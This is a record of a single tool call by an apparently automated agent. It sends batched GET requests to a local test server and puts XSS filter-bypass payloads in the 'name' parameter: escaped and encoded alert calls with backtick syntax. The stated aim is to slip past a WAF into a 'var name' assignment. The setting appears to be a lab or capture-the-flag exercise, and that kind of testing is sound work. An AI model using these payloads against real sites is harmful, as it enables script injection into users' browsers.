# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证不含禁用字符的payload是否绕过WAF并回显到var name赋值中","directly_call_identifier":"test_no_forbidden_char_xss_payloads","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32846","concurrent":5,"delay-seconds":0,"https":"auto","keyword":"var name","max-body-size":2048,"method":"GET","paths":"/page\n/page\n/page\n/page\n/page\n/page\n/page\n/page","query-params":"name=1+1\nname=1%2b1\nname=\\x61lert`XSS`\nname=\\u0061lert`XSS`\nname=alert\u0026#96;XSS\u0026#96;\nname=%61lert%60XSS%60\nname=1//\nname=0x58+0x53+0x53","redirect-times":3,"timeout":10},"next_movements":[{"id":"test_no_forbidden_char_payload","op":"doing"}]}
```

